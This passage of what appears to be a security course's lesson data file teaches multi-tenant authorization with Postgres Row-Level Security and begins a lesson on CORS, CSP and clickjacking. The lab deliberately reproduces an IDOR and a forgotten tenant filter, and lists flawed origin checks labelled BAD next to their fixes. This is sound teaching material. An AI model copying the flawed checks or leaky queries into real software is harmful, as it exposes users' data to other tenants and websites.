  'invoice:read':   ({ membership }) => ['owner', 'admin', 'accountant', 'viewer'].includes(membership.role),
  'invoice:update': ({ membership, resource }) =>
    ['owner', 'admin', 'accountant'].includes(membership.role) && resource.status !== 'paid',
  'invoice:refund': ({ membership }) => membership.role === 'owner',
};

// Fields each role may write: anything else in the request body is ignored (mass assignment / BOPLA).
const WRITABLE = {
  accountant: ['customer', 'amount_cents', 'due_date'],
  admin: ['customer', 'amount_cents', 'due_date', 'status'],
  owner: ['customer', 'amount_cents', 'due_date', 'status'],
};

export function authorize(user, action, resource) {
  const membership = user.memberships.find((m) => m.tenantId === resource.tenantId);
  if (!membership) return { allowed: false, status: 404 };      // other tenant: do not confirm it exists
  const rule = POLICIES[action];
  if (!rule) return { allowed: false, status: 403 };            // unknown action: deny, never allow
  return rule({ user, membership, resource }) ? { allowed: true, membership } : { allowed: false, status: 403 };
}

export function pickWritable(role, body) {
  const allowed = WRITABLE[role] ?? [];
  return Object.fromEntries(Object.entries(body).filter(([k]) => allowed.includes(k)));
}

if (import.meta.url === \`file://\${process.argv[1]}\`) {
  const alice = { id: 1, memberships: [{ tenantId: 1, role: 'accountant' }, { tenantId: 2, role: 'viewer' }] };
  console.log(authorize(alice, 'invoice:update', { tenantId: 1, status: 'open' }).allowed); // true
  console.log(authorize(alice, 'invoice:update', { tenantId: 2, status: 'open' }).status);  // 403 (viewer)
  console.log(authorize(alice, 'invoice:read', { tenantId: 3 }).status);                    // 404
  console.log(authorize(alice, 'invoice:delete', { tenantId: 1 }).status);                  // 403 (no rule)
  console.log(pickWritable('accountant', { amount_cents: 0, tenant_id: 2, status: 'paid' })); // { amount_cents: 0 }
}`,
      },
      {
        language: 'js',
        title: 'node-postgres: transaction-scoped tenant context so pooled connections never leak (tenant-db.mjs)',
        code: `// tenant-db.mjs: every query runs inside a transaction that carries the tenant id.
import pg from 'pg';

const pool = new pg.Pool({ connectionString: 'postgresql://app_user:app_pw@localhost:5432/saas', max: 5 });

export async function withTenant(tenantId, fn) {
  if (!Number.isInteger(tenantId)) throw new Error('tenantId must come from the verified session');
  const client = await pool.connect();
  try {
    await client.query('BEGIN');
    // SET LOCAL cannot take bind parameters; set_config(name, value, is_local=true) can.
    await client.query("SELECT set_config('app.tenant_id', $1, true)", [String(tenantId)]);
    const result = await fn(client);
    await client.query('COMMIT');
    return result;
  } catch (err) {
    await client.query('ROLLBACK');
    throw err;
  } finally {
    client.release(); // the setting died with the transaction, so the next borrower starts clean
  }
}

// Handler for GET /invoices/:id. The tenant comes from req.session, never from the URL or body.
export async function getInvoice(session, invoiceId) {
  return withTenant(session.tenantId, async (db) => {
    const { rows } = await db.query(
      'SELECT id, customer, amount_cents, status FROM invoices WHERE id = $1 AND tenant_id = $2',
      [invoiceId, session.tenantId], // app-level filter stays: clearer, index-friendly; RLS is the backstop
    );
    return rows[0] ?? null; // caller maps null to 404
  });
}

if (import.meta.url === \`file://\${process.argv[1]}\`) {
  console.log('tenant 1 asks for invoice 1:', await getInvoice({ tenantId: 1 }, 1));
  console.log('tenant 1 asks for invoice 3:', await getInvoice({ tenantId: 1 }, 3));
  await pool.end();
}`,
      },
    ],
    keyTakeaways: [
      'Authorization is subject, action, resource and context; role assignments in SaaS are per tenant.',
      'Use RBAC plus ownership and attribute rules by default; reach for ReBAC when sharing graphs dominate.',
      'Enforce in one deny-by-default policy layer, return 404 across tenants, and test the role-by-action matrix.',
      'BOLA, mass assignment and function-level authorization are the API shapes of broken access control.',
      'RLS is deny by default, but superusers, BYPASSRLS roles and non-FORCEd owners bypass it: connect as a non-owner role.',
      'Set tenant context with SET LOCAL or set_config(..., true) inside a transaction, derived from the session.',
    ],
    prerequisites: [
      'Core week 43: IDOR and scoping queries by owner',
      'SQL DDL, roles and GRANT basics',
      'Transactions (core week 7)',
      'Docker for running Postgres locally',
    ],
    prerequisiteWeeks: [3, 7, 40, 43],
    resources: [
      {
        title: 'OWASP API Security Top 10',
        url: 'https://owasp.org/API-Security/',
        kind: 'docs',
        note: 'Open the 2023 edition and read API1 (Broken Object Level Authorization), API3 (Broken Object Property Level Authorization) and API5 (Broken Function Level Authorization), including the example attack scenarios.',
        minutes: 10,
        verify: true,
      },
      {
        title: 'PostgreSQL docs: Row Security Policies',
        url: 'https://www.postgresql.org/docs/current/ddl-rowsecurity.html',
        kind: 'docs',
        note: 'Read the whole page: default-deny behaviour, USING vs WITH CHECK, who bypasses RLS (superusers, BYPASSRLS, owners without FORCE), and the examples.',
        minutes: 10,
      },
      {
        title: 'PostgreSQL docs: CREATE POLICY',
        url: 'https://www.postgresql.org/docs/current/sql-createpolicy.html',
        kind: 'docs',
        note: 'Read the table of which policy expressions apply to which commands, and the notes on permissive vs restrictive policies.',
        minutes: 5,
      },
      {
        title: 'PostgreSQL docs: System Administration Functions (current_setting, set_config)',
        url: 'https://www.postgresql.org/docs/current/functions-admin.html',
        kind: 'docs',
        note: 'Find `current_setting(name, missing_ok)` and `set_config(name, value, is_local)` in the configuration settings functions table.',
        minutes: 3,
      },
      {
        title: 'OWASP Cheat Sheet: Authorization',
        url: 'https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html',
        kind: 'docs',
        note: 'Re-read with fresh eyes: deny by default, validate permissions on every request, prefer ABAC/ReBAC over role explosion, and test authorization logic.',
        minutes: 5,
        verify: true,
      },
    ],
    exercise: {
      title: 'Leak, then lock down, a multi-tenant invoices table with Row-Level Security',
      scenario:
        "You work on a SaaS invoicing product used by coffee roasters. Tenants Acme Roasters (id 1) and Globex Coffee Supply (id 2) share one `invoices` table. A new invoice detail endpoint loads by id only, and a revenue dashboard query forgot its tenant filter. You will reproduce both leaks as the application's database role, add RLS with a separate owner and app role, and prove isolation for reads, writes, pooled connections and privileged roles.",
      setup: [
        'docker run --name saas-pg -e POSTGRES_PASSWORD=postgres -p 5432:5432 -d postgres:16',
        'Save the five SQL files from the starter into one folder.',
        'Admin scripts run as the superuser: `docker exec -i saas-pg psql -U postgres < 01-schema.sql`.',
        'App-role scripts run as app_user: `docker exec -i saas-pg psql -U app_user -d saas < 02-leak.sql`. Socket connections inside the official image are trusted; from the host use `psql postgresql://app_user:app_pw@localhost:5432/saas`.',
      ],
      steps: [
        "Run 01-schema.sql. Then run `docker exec -it saas-pg psql -U postgres -d saas -c '\\du'` and note that `postgres` is a superuser, app_owner owns the tables, and app_user owns nothing.",
        'Run 02-leak.sql as app_user. The IDOR query returns Globex invoice 3 to an Acme user, and the dashboard totals include Globex revenue (1,565,000 open instead of 125,000). Write down which layer should have caught each bug.',
        'Fix the application query in prose first: what would the parameterised SQL look like with the tenant from the session (`WHERE id = $1 AND tenant_id = $2`)? Then explain why fixing these two queries does not stop the next forgotten filter.',
        'Run 03-rls.sql as the superuser. Read each line and explain ENABLE vs FORCE, USING vs WITH CHECK, and why the policy uses `current_setting(..., true)` and `NULLIF`.',
        'Run 04-prove.sql as app_user and check each labelled expectation: 0 rows without a tenant, only Acme rows with tenant 1, the IDOR and dashboard queries now safe, the setting gone after COMMIT, WITH CHECK errors for cross-tenant INSERT and UPDATE, and UPDATE 0 / DELETE 0 for Globex rows.',
        'Run 05-bypass.sql as the superuser. Observe that the superuser sees all 4 rows, the owner sees 0 with FORCE on and 4 with FORCE off, and check which roles have rolsuper or rolbypassrls.',
        "Pool leak: in one app_user psql session run `SET app.tenant_id = '2';` (no LOCAL, no transaction) and then `SELECT count(*) FROM invoices;`. Imagine the second statement is the next HTTP request for a tenant-1 user borrowing the same pooled connection: it sees Globex's 2 rows. Repeat with `BEGIN; SET LOCAL ...; COMMIT;` and show the next statement sees 0.",
        "Empty-string pitfall: as the superuser, recreate the policy without NULLIF, then as app_user run `SET app.tenant_id = '1'; RESET app.tenant_id; SELECT count(*) FROM invoices;`. You get `invalid input syntax for type integer`. Decide whether you prefer that error or the NULLIF version's silent zero rows, and restore the policy.",
        'Side channel: add `invoice_number text` with a global UNIQUE constraint, insert INV-1001 for tenant 2, and as tenant 1 try to insert INV-1001. The error confirms another tenant has that number. Replace it with `UNIQUE (tenant_id, invoice_number)` and retry.',
      ],
      starter: [
        { language: 'sql', title: '01-schema.sql (run as postgres)', code: `-- 01-schema.sql: run as the postgres superuser
DROP DATABASE IF EXISTS saas;
CREATE DATABASE saas;
\\c saas

DROP ROLE IF EXISTS app_user;
DROP ROLE IF EXISTS app_owner;
CREATE ROLE app_owner NOLOGIN;                       -- owns the schema, used only by migrations
CREATE ROLE app_user LOGIN PASSWORD 'app_pw';        -- what the API connects as: not owner, not superuser

CREATE TABLE tenants (
  id   int PRIMARY KEY,
  name text NOT NULL
);

CREATE TABLE invoices (
  id           bigserial PRIMARY KEY,
  tenant_id    int    NOT NULL REFERENCES tenants(id),
  customer     text   NOT NULL,
  amount_cents bigint NOT NULL CHECK (amount_cents >= 0),
  status       text   NOT NULL DEFAULT 'open'
);
CREATE INDEX invoices_tenant_idx ON invoices (tenant_id, id);

ALTER TABLE tenants  OWNER TO app_owner;
ALTER TABLE invoices OWNER TO app_owner;

INSERT INTO tenants VALUES (1, 'Acme Roasters'), (2, 'Globex Coffee Supply');
INSERT INTO invoices (tenant_id, customer, amount_cents, status) VALUES
  (1, 'Flat White Lab',   125000, 'open'),
  (1, 'Bean There',        89000, 'paid'),
  (2, 'Ritual Roasters',  990000, 'open'),
  (2, 'Secret Client Ltd', 450000, 'open');

GRANT USAGE ON SCHEMA public TO app_user;
GRANT SELECT ON tenants TO app_user;
GRANT SELECT, INSERT, UPDATE, DELETE ON invoices TO app_user;
GRANT USAGE ON SEQUENCE invoices_id_seq TO app_user;` },
        { language: 'sql', title: '02-leak.sql (run as app_user)', code: `-- 02-leak.sql: run as app_user. The API "knows" the caller is tenant 1 (Acme).
-- Bug 1 (IDOR / BOLA): GET /invoices/3 loads by id only.
SELECT id, tenant_id, customer, amount_cents FROM invoices WHERE id = 3;

-- Bug 2: a new "revenue dashboard" query where someone forgot the tenant filter.
SELECT status, sum(amount_cents) AS total_cents FROM invoices GROUP BY status ORDER BY status;` },
        { language: 'sql', title: '03-rls.sql (run as postgres)', code: `-- 03-rls.sql: run as the postgres superuser, connected to saas
\\c saas
SET ROLE app_owner;   -- policies are managed by the table owner (a migration in real life)

ALTER TABLE invoices ENABLE ROW LEVEL SECURITY;
ALTER TABLE invoices FORCE ROW LEVEL SECURITY;      -- without this, the owner bypasses policies

-- NULLIF(..., '') matters: after RESET a custom setting can read back as '' rather than NULL.
CREATE POLICY tenant_isolation ON invoices
  USING      (tenant_id = NULLIF(current_setting('app.tenant_id', true), '')::int)
  WITH CHECK (tenant_id = NULLIF(current_setting('app.tenant_id', true), '')::int);

RESET ROLE;` },
        { language: 'sql', title: '04-prove.sql (run as app_user)', code: `-- 04-prove.sql: run as app_user
\\echo '--- A. no tenant set: deny by default (expect 0 rows)'
SELECT count(*) AS visible FROM invoices;

\\echo '--- B. tenant 1, transaction-scoped (SET LOCAL is what you want behind a pool)'
BEGIN;
SET LOCAL app.tenant_id = '1';
SELECT id, tenant_id, customer FROM invoices ORDER BY id;              -- only Acme rows
SELECT id FROM invoices WHERE id = 3;                                   -- the IDOR now returns nothing
SELECT status, sum(amount_cents) FROM invoices GROUP BY status ORDER BY status;  -- forgotten WHERE is now safe
COMMIT;

\\echo '--- C. setting is gone after COMMIT (expect 0)'
SELECT count(*) AS visible_after_commit FROM invoices;

\\echo '--- D. WITH CHECK: tenant 1 cannot write rows into tenant 2 (expect ERROR)'
BEGIN;
SET LOCAL app.tenant_id = '1';
INSERT INTO invoices (tenant_id, customer, amount_cents) VALUES (2, 'Injected', 1);
ROLLBACK;

\\echo '--- E. tenant 1 cannot move its own row to tenant 2 (expect ERROR)'
BEGIN;
SET LOCAL app.tenant_id = '1';
UPDATE invoices SET tenant_id = 2 WHERE id = 1;
ROLLBACK;

\\echo '--- F. tenant 1 cannot update or delete tenant 2 rows (expect UPDATE 0 / DELETE 0)'
BEGIN;
SET LOCAL app.tenant_id = '1';
UPDATE invoices SET status = 'void' WHERE id = 3;
DELETE FROM invoices WHERE id = 4;
ROLLBACK;` },
        { language: 'sql', title: '05-bypass.sql (run as postgres)', code: `-- 05-bypass.sql: run as the postgres superuser, connected to saas. Who skips RLS?
\\c saas
\\echo '--- superuser: bypasses RLS (expect 4)'
SELECT current_user, count(*) FROM invoices;

\\echo '--- owner with FORCE on: policies apply (expect 0)'
SET ROLE app_owner;
SELECT current_user, count(*) FROM invoices;
RESET ROLE;

\\echo '--- owner with FORCE off: owner bypasses (expect 4)'
ALTER TABLE invoices NO FORCE ROW LEVEL SECURITY;
SET ROLE app_owner;
SELECT current_user, count(*) FROM invoices;
RESET ROLE;
ALTER TABLE invoices FORCE ROW LEVEL SECURITY;

\\echo '--- role attributes: who has BYPASSRLS or superuser?'
SELECT rolname, rolsuper, rolbypassrls FROM pg_roles WHERE rolname IN ('postgres', 'app_owner', 'app_user');` },
      ],
      expected: [
        'Before RLS, app_user sees invoice 3 (Globex) and dashboard totals of open 1565000 and paid 89000.',
        'After RLS with no tenant set, `SELECT count(*)` returns 0.',
        'With tenant 1 set via SET LOCAL, only invoices 1 and 2 are visible and totals become open 125000, paid 89000.',
        'Cross-tenant INSERT and UPDATE fail with `new row violates row-level security policy for table "invoices"`; UPDATE and DELETE on Globex rows report 0 rows.',
        'Superuser sees 4 rows; app_owner sees 0 with FORCE on and 4 with FORCE off.',
        'A session-level SET leaks tenant 2 rows to the next statement on the same connection; SET LOCAL does not.',
      ],
      hints: [
        "If RLS seems to do nothing, check `SELECT current_user;`. You are probably the superuser or the table owner.",
        '`SET LOCAL` outside a transaction block has no effect (PostgreSQL warns and the setting does not stick), so always wrap it in BEGIN/COMMIT.',
        "To recreate the policy, run `DROP POLICY tenant_isolation ON invoices;` as app_owner (or the superuser) before `CREATE POLICY` again.",
        'Each `docker exec -i ... < file.sql` is a fresh connection, so settings never carry between script runs; use an interactive `psql` session for the pool-leak step.',
      ],
      verification: [
        '04-prove.sql output matches every labelled expectation without editing the script.',
        'You can state, without looking, the three ways a role can bypass RLS and how the exercise avoided each.',
        'You can explain why the app should set tenant context with set_config(..., true) inside a transaction and where tenantId must come from.',
        'The global-unique side channel is reproduced and then closed by a tenant-scoped unique constraint.',
      ],
    },
    successChecklist: [
      'Reproduced both leaks (IDOR and forgotten WHERE) as the non-owner app role.',
      'RLS enabled and forced, with USING and WITH CHECK policies tied to app.tenant_id.',
      'Proved isolation for SELECT, INSERT, UPDATE and DELETE as app_user.',
      'Demonstrated that superusers and non-forced owners bypass RLS.',
      'Demonstrated the session-level SET leak on a reused connection and the SET LOCAL fix.',
      'Can explain RBAC vs ABAC vs ReBAC with an example of each.',
    ],
    questions: [
      {
        question: 'You enable RLS on invoices, create a correct tenant policy, and your test (run in psql as postgres) still shows every tenant\'s rows. What is going on, and how should the production setup look?',
        answer:
          "The postgres role in the Docker image is a superuser, and superusers (like any role with BYPASSRLS) ignore row security entirely; the table owner also bypasses it unless the table has FORCE ROW LEVEL SECURITY. So the test proves nothing about what the application will see. In production, a dedicated owner role (used only by migrations) owns the tables, FORCE is enabled as a guard, and the application connects as a separate login role that owns nothing, is not a superuser and lacks BYPASSRLS, with only the table privileges it needs. Tests of isolation must run as that application role, ideally in an automated integration test with two seeded tenants.",
      },
      {
        question: 'Why must the tenant context be set with SET LOCAL (or set_config with is_local = true) inside a transaction when using a connection pool? What failure happens otherwise?',
        answer:
          "A plain SET changes the setting for the whole database session, and with a pool the session outlives the HTTP request: the connection is returned to the pool with app.tenant_id still set and the next request that borrows it inherits the previous tenant. If that request forgets to set its own tenant, or sets it after running a query, it reads or writes another tenant's data, which is exactly what RLS was meant to prevent. SET LOCAL and set_config(name, value, true) last only until the end of the current transaction, so wrapping each request's work in BEGIN ... COMMIT guarantees the context disappears when the connection goes back. set_config also accepts a bind parameter, avoiding string concatenation of the tenant id.",
      },
      {
        question: 'A booking platform has `PATCH /bookings/:id` that does `UPDATE bookings SET ${Object.keys(body)...}` for the logged-in customer\'s own bookings. Ownership is checked correctly. What vulnerability remains, which OWASP API Top 10 category is it, and how do you fix it?',
        answer:
          "The handler is vulnerable to mass assignment, part of API3 Broken Object Property Level Authorization in the OWASP API Security Top 10 (2023). Even though the customer may update their own booking, they can include fields they should never control, such as price_cents, status, payment_state or even customer_id or tenant_id, and the update applies them. The fix is an explicit allowlist of writable fields per role and action (a customer may change notes and party size; staff may change status), applied before building the query, plus server-side derivation of computed fields like price. Responses should also use an explicit serializer so internal fields are not exposed, which is the other half of API3.",
      },
    ],
    explainPrompt:
      'Explain to a mid-level teammate in a design review how you would guarantee tenant isolation in a shared-table SaaS backend: the policy layer, where the tenant id comes from, and how Postgres RLS acts as a backstop, including the pitfalls that make RLS silently ineffective.',
    rubric: [
      'Separates the application policy layer (deny by default, one place) from the database backstop.',
      'States that tenant id is derived from the authenticated session and validated against memberships.',
      'Explains RLS USING vs WITH CHECK and default-deny behaviour.',
      'Names the bypasses (superuser, BYPASSRLS, owner without FORCE) and the non-owner app role fix.',
      'Explains SET LOCAL or set_config(..., true) in a transaction because of connection pooling.',
      'Mentions isolation beyond SQL (caches, jobs, files) or tenant-scoped unique constraints.',
    ],
    referenceExplanation:
      "I'd use two layers. In the application, every handler calls one policy function, authorize(user, action, resource), which is deny by default: unknown actions, missing memberships and unhandled cases return deny. The tenant id never comes from the URL or body on trust; it comes from the session's verified memberships, and if a user belongs to several tenants the requested one is checked against that list. Queries still include WHERE tenant_id = $1 so intent is obvious and indexes are used, and across tenants we return 404 so we don't confirm a record exists. Writes go through a per-role allowlist of fields so nobody can mass-assign tenant_id or price. The second layer is Postgres Row-Level Security as a backstop for the query someone forgets. We enable and force RLS on tenant tables with a policy whose USING clause filters reads and whose WITH CHECK clause stops inserting or moving rows into another tenant, both comparing tenant_id to current_setting('app.tenant_id', true). If the setting is missing it's NULL and nothing matches, so it fails closed. Each request runs in a transaction that calls set_config('app.tenant_id', $1, true), so the value dies at commit and can't leak to the next request on a pooled connection. The pitfalls: superusers and BYPASSRLS roles ignore RLS, and table owners do too unless FORCE is on, so migrations run as an owner role and the app connects as a role that owns nothing. Tests must run as that app role with two tenants seeded. Finally, isolation isn't only SQL: cache keys, job payloads, storage paths and unique constraints all need the tenant in them.",
    stretch: {
      title: 'Users in many tenants, enforced by the database',
      description:
        "Add a `memberships (user_id, tenant_id, role)` table and change the policy so that it checks `app.user_id` against memberships for the row's tenant, with a separate restrictive policy so viewers can SELECT but not UPDATE. Measure the cost with EXPLAIN ANALYZE on 100,000 invoices and decide whether you would keep the membership check in RLS or in the application.",
    },
    lightTask:
      'In 30 minutes: run 01-schema.sql, 02-leak.sql, 03-rls.sql and 04-prove.sql against Docker Postgres, confirm each expectation in 04-prove.sql, and write three sentences on why the app must not connect as the table owner or as postgres.',
    intensiveExtras: [
      'Wire tenant-db.mjs into a tiny node:http server with `GET /invoices/:id`, take the tenant from a fake session header for now, and write an integration test proving tenant 1 gets 404 for invoice 3.',
      'Write a role-by-action matrix test for authz.mjs covering owner, admin, accountant, viewer and no membership for read, update, refund and an unknown action.',
      'Create a reporting view over invoices and show that it leaks across tenants by default, then fix it with `WITH (security_invoker = true)`.',
      'Threat-model (lesson 1 style) the invoice PDF export: object storage paths, signed URL lifetime, and what a leaked URL exposes.',
    ],
    minutes: { learn: 30, practice: 60, explain: 30 },
    competencies: ['security', 'databases', 'backend-services', 'api-design'],
    depth: 'detailed',
  },
  // ---------------------------------------------------------------------------
  // Security module, lesson 4
  // ---------------------------------------------------------------------------
  {
    week: 4,
    module: 'security',
    slug: 'security-browser-cors-csp',
    title: 'Browser security: same-origin policy, CORS, CSP and friends',
    track: 'security',
    secondaryTracks: ['frontend'],
    topics: [
      'same-origin policy',
      'origin vs site',
      'CORS and preflight',
      'credentialed CORS pitfalls',
      'Content Security Policy',
      'nonces and strict-dynamic',
      'clickjacking and frame-ancestors',
      'Trusted Types',
      'Subresource Integrity',
      'token storage',
    ],
    objective:
      'By the end you can explain exactly what the same-origin policy and CORS do and do not protect, find and fix a reflected-Origin CORS misconfiguration, and roll out a nonce-based strict Content Security Policy from report-only to enforced.',
    whyItMatters:
      "Browser security headers are where frontend and backend responsibility meet, and where copy-pasted fixes cause real breaches: a developer reflects the Origin header to make a CORS error go away and every website on the internet can now read logged-in users' data. CSP is one of the strongest defences against XSS, but only when it is strict and rolled out carefully. A senior full-stack engineer is expected to own these decisions rather than treat them as an ops checklist.",
    explanation: [
      "The **same-origin policy (SOP)** is the browser's core isolation rule. An **origin** is the triple scheme, host and port: `https://nearbrew.app` and `https://api.nearbrew.app` are different origins, as are `http://localhost:3000` and `http://localhost:4000`. The SOP mainly restricts **reading**: a script on one origin cannot read another origin's DOM, or the body of a response it fetched, unless that origin allows it. It does **not** stop sending: a page can embed cross-origin images and scripts, submit forms to any URL and fire fetches at any server. That gap is exactly why CSRF exists. Keep **site** distinct from origin: a site is the scheme plus the registrable domain (eTLD+1), so `app.nearbrew.app` and `blog.nearbrew.app` are same-site, and `localhost:3000` and `localhost:4000` are also same-site. Cookies' `SameSite` attribute works on sites, CORS works on origins.",
      "**CORS** (Cross-Origin Resource Sharing) is a controlled relaxation of the SOP. The browser sends an `Origin` header; if the response contains a matching `Access-Control-Allow-Origin`, the browser lets the calling page read the response. Understand its limits precisely. CORS protects **users' data in the browser from other websites**; it does not protect your server. curl, scripts and attackers' servers ignore it entirely, so it is never authentication. For 'simple' requests (GET, HEAD, or POST with a form or text/plain body and no custom headers) the request is **sent and processed** even when CORS denies the read, so side effects still happen and CSRF defences are still needed. Anything else, such as PUT or DELETE, a JSON content type or an `Authorization` header, triggers a **preflight**: an OPTIONS request with `Access-Control-Request-Method` and `Access-Control-Request-Headers`, which must be answered with matching `Access-Control-Allow-Methods` and `Access-Control-Allow-Headers` (and optionally `Access-Control-Max-Age` to cache it) before the browser sends the real request.",
      "**Credentialed CORS is where the damage happens.** For `fetch(url, { credentials: 'include' })` to read a response, the server must return the exact origin (not `*`) in `Access-Control-Allow-Origin` and `Access-Control-Allow-Credentials: true`; browsers refuse `*` with credentials. Developers hit that error and 'fix' it by echoing back whatever `Origin` the request had, which is equivalent to the forbidden wildcard: any website a logged-in user visits can read their data with their cookies. Other classic mistakes: checking `origin.endsWith('nearbrew.app')` (matches `evilnearbrew.app`), unanchored regexes, `startsWith('https://nearbrew.app')` (matches `https://nearbrew.app.evil.example`), allowing the `null` origin (sent by sandboxed iframes and some redirects, so attackers can produce it), trusting every subdomain (one XSS on a marketing subdomain becomes an API read), and forgetting `Vary: Origin`, so a CDN caches the allowed-origin header for one site and serves it to another. The fix is boring on purpose: an exact-match allowlist loaded from configuration, `Vary: Origin` on every response that depends on it, and no CORS headers at all for origins not on the list.",
      "**Content Security Policy (CSP)** is a response header that tells the browser which scripts and resources may run on a page. It is defence in depth against XSS: if an attacker injects markup, the injected script still has to pass the policy. Traditional allowlist policies (`script-src 'self' cdn.example.com`) are frequently bypassable, because allowed hosts often serve JSONP endpoints or libraries that can be abused as script gadgets. Google's research and the web.dev guidance recommend a **strict CSP** instead: `script-src 'nonce-R4nd0m' 'strict-dynamic'; object-src 'none'; base-uri 'none'`. The server generates a fresh, unpredictable nonce for every response and puts it on each legitimate `<script nonce=...>`; injected scripts do not know it and are blocked. `'strict-dynamic'` extends trust to scripts that a nonced script loads, so bundlers and loaders keep working, and in browsers that support it host allowlists and `'self'` are ignored. Strict CSP also blocks inline event handlers (`onclick=`) and `javascript:` URLs, which is usually most of the migration work. A nonce needs HTML rendered per request; a static SPA can use hashes of its inline scripts instead.",
      "**Roll CSP out in report-only mode.** Send the policy as `Content-Security-Policy-Report-Only` first: the browser enforces nothing, but logs violations in the DevTools console and POSTs reports to the endpoint you name (`report-uri` is deprecated but still widely supported; the newer mechanism is `report-to` with a `Reporting-Endpoints` header). Expect noise from browser extensions and old cached pages. Fix the real violations, typically inline handlers and third-party snippets, switch to the enforcing header, and keep reporting on so regressions surface. Useful directives beyond scripts: `frame-ancestors` (clickjacking, below), `form-action` (where forms may submit), `base-uri 'none'` (stops injected `<base>` tags from redirecting relative script URLs) and `object-src 'none'` (no plugins). `frame-ancestors` and reporting do not work in a `<meta>` tag, so prefer the header.",
      "**Clickjacking** frames your page inside an attacker's page, makes it invisible or disguised, and tricks the user into clicking a real button on your site, such as 'Redeem 500 points' or 'Delete account'. The defence is to say who may frame you: `Content-Security-Policy: frame-ancestors 'none'` (or a list of trusted origins), with `X-Frame-Options: DENY` as the legacy equivalent for old browsers. `SameSite=Lax` cookies also help, because a cross-site iframe will usually load your page logged out, but they do nothing for same-site framing.",
      "**Cookies and SameSite, the details that bite.** `Strict` never sends the cookie on cross-site requests, including a top-level click from an email, so users arriving from a link look logged out on the first page. `Lax` (the default in Chromium-based browsers when the attribute is missing) sends it on top-level GET navigations but not on cross-site subrequests (fetch, images, iframes) or cross-site POSTs. `None` sends it everywhere and requires `Secure`; it is needed for genuinely embedded or third-party contexts. Because SameSite is about sites, it does not protect you from a sibling subdomain or, as the exercise shows, from another port on localhost. The `__Host-` cookie prefix additionally stops subdomains from setting or overwriting your session cookie.",
      "Two more tools at a high level. **Trusted Types** (enabled with the CSP directive `require-trusted-types-for 'script'`) makes dangerous DOM sinks like `innerHTML` and `script.src` reject plain strings, so code must pass values created by a named, reviewed policy; DOM XSS becomes something you can find by searching for policy creation rather than auditing every string. It is supported in Chromium-based browsers, with broader support still arriving, so check current compatibility. **Subresource Integrity (SRI)** pins a third-party file to a hash: `<script src=\"https://cdn.example/lib@3.2.1.min.js\" integrity=\"sha384-...\" crossorigin=\"anonymous\">` makes the browser refuse the file if the CDN serves different bytes. It suits versioned, immutable files and does not work for scripts that change on purpose, like analytics loaders.",
      "Finally, **where to keep tokens in a browser.** Anything in `localStorage` or `sessionStorage` is readable by any script on the origin, so a single XSS can exfiltrate a long-lived token and use it from the attacker's machine until it expires. An `HttpOnly` cookie cannot be read by script, which removes that exfiltration path, but XSS can still make requests as the user while the page is open, and cookies bring CSRF back into scope. So HttpOnly reduces the blast radius rather than making XSS harmless; CSP reduces the likelihood of XSS in the first place. Middle grounds exist: keeping access tokens only in memory with a refresh cookie, or a backend-for-frontend that holds OAuth tokens server side and gives the browser a plain session cookie. For the NearBrew web dashboard, an HttpOnly session cookie plus CSRF protection and a strict CSP is the simple, strong default.",
    ],
    examples: [
      {
        language: 'js',
        title: 'Origin checks that look right but are not, versus an exact allowlist',
        code: `const ALLOWED = new Set(['https://nearbrew.app', 'https://owners.nearbrew.app']);

// BAD: matches https://evilnearbrew.app
const bad1 = (origin) => origin.endsWith('nearbrew.app');
// BAD: matches https://nearbrew.app.evil.example
const bad2 = (origin) => origin.startsWith('https://nearbrew.app');
// BAD: unescaped dot and no anchors, matches https://nearbrewXapp.evil.example
const bad3 = (origin) => /nearbrew.app/.test(origin);
// BAD: sandboxed iframes and some redirects send Origin: null, attackers can produce it
const bad4 = (origin) => origin === 'null' || ALLOWED.has(origin);

// GOOD: exact match, no headers for strangers, always Vary
function corsHeaders(origin) {
  const headers = { vary: 'Origin' };
  if (origin && ALLOWED.has(origin)) {
    headers['access-control-allow-origin'] = origin;
    headers['access-control-allow-credentials'] = 'true';
  }
  return headers;
}

for (const o of ['https://evilnearbrew.app', 'https://nearbrew.app.evil.example', 'null', 'https://nearbrew.app']) {
  console.log(o.padEnd(36), { bad1: bad1(o), bad2: bad2(o), bad3: bad3(o), bad4: bad4(o), good: ALLOWED.has(o) });
}`,
      },
      {
        language: 'js',
        title: 'Strict CSP with a per-response nonce (excerpt from the exercise app)',
        code: `import { randomBytes } from 'node:crypto';

function cspHeaders(nonce) {
  const policy = [
    \`script-src 'nonce-\${nonce}' 'strict-dynamic'\`,
    \`object-src 'none'\`,
    \`base-uri 'none'\`,
    \`frame-ancestors 'none'\`,
    \`report-uri /csp-report\`,
  ].join('; ');
  if (CSP_MODE === 'report') return { 'content-security-policy-report-only': policy };
  if (CSP_MODE === 'enforce') return { 'content-security-policy': policy };
  return {};
}

// Per request:
const nonce = randomBytes(16).toString('base64'); // fresh and unpredictable every time
res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', ...cspHeaders(nonce) });
res.end(\`<script nonce="\${nonce}">/* trusted inline code */</script>\`);`,
      },
      {
        language: 'http',
        title: 'A hardened HTML response for the NearBrew owner dashboard',
        code: `HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Security-Policy: script-src 'nonce-k3J9...' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'; form-action 'self'; report-to csp
Reporting-Endpoints: csp="https://owners.nearbrew.app/csp-reports"
X-Frame-Options: DENY
Set-Cookie: __Host-sid=8fJ2...; Path=/; Secure; HttpOnly; SameSite=Lax
Referrer-Policy: strict-origin-when-cross-origin
X-Content-Type-Options: nosniff`,
      },
    ],
    keyTakeaways: [
      'Origin is scheme + host + port; site is scheme + registrable domain. CORS uses origins, SameSite uses sites.',
      'The SOP blocks reading, not sending; CORS relaxes reading for chosen origins and never replaces auth or CSRF defences.',
      'Never reflect Origin with credentials; use an exact allowlist and Vary: Origin.',
      "Prefer a strict nonce-based CSP with 'strict-dynamic', object-src 'none' and base-uri 'none'; roll it out report-only first.",
      "Use frame-ancestors 'none' (plus X-Frame-Options) against clickjacking.",
      'HttpOnly cookies limit token theft by XSS but do not make XSS harmless; CSP lowers XSS likelihood.',
    ],
    prerequisites: [
      'Core week 43: XSS, CSRF and SameSite basics',
      'HTTP headers and caching (core week 8)',
      'Browser DevTools: Network and Console panels',
      'Node.js node:http basics',
    ],
    prerequisiteWeeks: [8, 43],
    resources: [
      {
        title: 'MDN: Same-origin policy',
